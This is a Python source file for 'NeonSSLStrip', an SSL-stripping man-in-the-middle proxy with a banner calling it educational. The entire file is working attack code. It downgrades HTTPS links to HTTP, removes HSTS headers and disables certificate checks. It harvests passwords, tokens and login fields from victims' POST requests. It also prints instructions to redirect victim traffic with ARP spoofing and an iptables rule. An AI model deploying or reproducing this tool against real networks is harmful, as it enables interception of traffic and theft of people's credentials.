#!/usr/bin/env python3
"""NeonSSLStrip - SSL/TLS Stripping & MITM Proxy v1.0
   Educational tool demonstrating HTTP downgrade attacks."""
import http.server,threading,socket,ssl,sys,re,urllib.request,urllib.error
from urllib.parse import urlparse,urljoin
C="\033[38;2;0;255;255m";G="\033[38;2;57;255;20m";R="\033[38;2;255;50;50m"
Y="\033[38;2;255;255;0m";B="\033[1m";E="\033[0m";DIM="\033[38;2;100;100;120m"
BANNER=f"{R}{B}\n  NeonSSLStrip v1.0 — SSL Stripping & MITM Proxy\n  [Educational — Authorized Use Only]\n{E}"

credentials_log=[]
traffic_log=[]

class SSLStripHandler(http.server.BaseHTTPRequestHandler):
    def log_message(self,fmt,*args): pass  # silence default logging

    def do_GET(self): self.proxy_request("GET")
    def do_POST(self): self.proxy_request("POST")
    def do_request(self): self.proxy_request(self.command)

    def proxy_request(self, method):
        target=self.path
        if not target.startswith("http"):
            target=f"http://{self.headers.get('Host','localhost')}{self.path}"
        # Log all traffic
        host=self.headers.get("Host","?")
        traffic_log.append(f"{method} {target}")

        # Detect credentials in POST body
        if method=="POST":
            length=int(self.headers.get("Content-Length",0))
            body=self.rfile.read(length).decode(errors="replace") if length else ""
            keywords=["password","passwd","pass","pwd","secret","token","user","login","email"]
            if any(k in body.lower() for k in keywords):
                cred=f"{host} | {body[:200]}"
                credentials_log.append(cred)
                print(f"\n{R}{B}[!] CREDENTIAL CAPTURED:{E}")
                print(f"  {R}{cred}{E}\n")
        try:
            req=urllib.request.Request(target,method=method)
            for h,v in self.headers.items():
                if h.lower() not in("host","connection","content-length"): req.add_header(h,v)
            ctx=ssl.create_default_context()
            ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
            resp=urllib.request.urlopen(req,timeout=10,context=ctx)
            body_resp=resp.read()
            # Strip HTTPS links
            try:
                text=body_resp.decode("utf-8",errors="replace")
                text=re.sub(r"https://","http://",text)
                text=re.sub(r"Strict-Transport-Security[^\r\n]*","",text,flags=re.IGNORECASE)
                body_resp=text.encode("utf-8",errors="replace")
            except: pass
            self.send_response(resp.status)
            for h,v in resp.headers.items():
                if h.lower() not in("strict-transport-security","content-length","transfer-encoding"):
                    self.send_header(h,v)
            self.send_header("Content-Length",len(body_resp))
            self.end_headers()
            self.wfile.write(body_resp)
        except Exception as e:
            self.send_error(502,str(e))

def start_proxy(host="0.0.0.0", port=8080):
    print(BANNER)
    print(f"{C}[*] SSL Strip proxy on {host}:{port}{E}")
    print(f"{Y}[i] Route victim traffic here via ARP spoof + iptables redirect{E}\n")
    print(f"{DIM}iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port {port}{E}\n")
    srv=http.server.HTTPServer((host,port),SSLStripHandler)
    t=threading.Thread(target=srv.serve_forever,daemon=True); t.start()
    print(f"{G}[+] Proxy running. Ctrl+C to stop.{E}\n")
    try:
        while True:
            import time; time.sleep(1)
            if credentials_log or len(traffic_log)%50==0:
                print(f"\r{DIM}Requests: {len(traffic_log)}  Credentials: {R}{len(credentials_log)}{E}",end="",flush=True)
    except KeyboardInterrupt:
        print(f"\n\n{C}[*] Summary:{E}")
        print(f"  Requests proxied: {len(traffic_log)}")
        print(f"  Credentials captured: {R}{len(credentials_log)}{E}")
        for c in credentials_log: print(f"    {R}{c}{E}")

def main():
    import argparse
    parser=argparse.ArgumentParser(description="NeonSSLStrip")
    parser.add_argument("--host",default="0.0.0.0"); parser.add_argument("--port",type=int,default=8080)
    args=parser.parse_args()
    start_proxy(args.host,args.port)

if __name__=="__main__": main()
